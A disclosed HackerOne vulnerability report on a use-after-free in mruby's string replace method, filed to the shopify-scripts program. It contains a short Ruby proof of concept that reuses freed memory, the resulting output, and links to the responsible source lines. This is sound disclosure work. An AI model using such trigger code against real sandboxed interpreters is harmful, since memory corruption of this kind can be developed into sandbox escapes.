---
title: "Use After Free in str_replace"
type: raw-vuln-report
source: hackerone
program: shopify-scripts
platform_id: "193143"
url: https://hackerone.com/reports/193143
state: closed
published: 2017-01-31
submitted: 2016-12-21
fetched_at: 2026-11-04
immutable: true
---

# Use After Free in str_replace

## Report Details
- **Report ID**: 193143
- **URL**: https://hackerone.com/reports/193143
- **State**: Closed
- **Severity**: N/A
- **Submitted**: 2016-12-21T18:03:59.324Z
- **Disclosed**: 2017-01-31T04:35:48.615Z

## Reporter
- **Username**: tunz
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: shopify-scripts

## Vulnerability Information
#PoC
```ruby
$a = "A"*50
$a.replace($a)
$b = "B"*50
puts $a
```

#Output
```
$ ./bin/mruby test6.rb
BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB
```

The output should be "AAA...", but it prints "BBB...".

#Cause
`$a` is freed in https://github.com/mruby/mruby/blob/5e3077c00da721ede78c07d2f2e261aded74e7b6/src/string.c#L523
and, the pointer is assigned to the same pointer in https://github.com/mruby/mruby/blob/5e3077c00da721ede78c07d2f2e261aded74e7b6/src/string.c#L531



## Attachments
No attachments
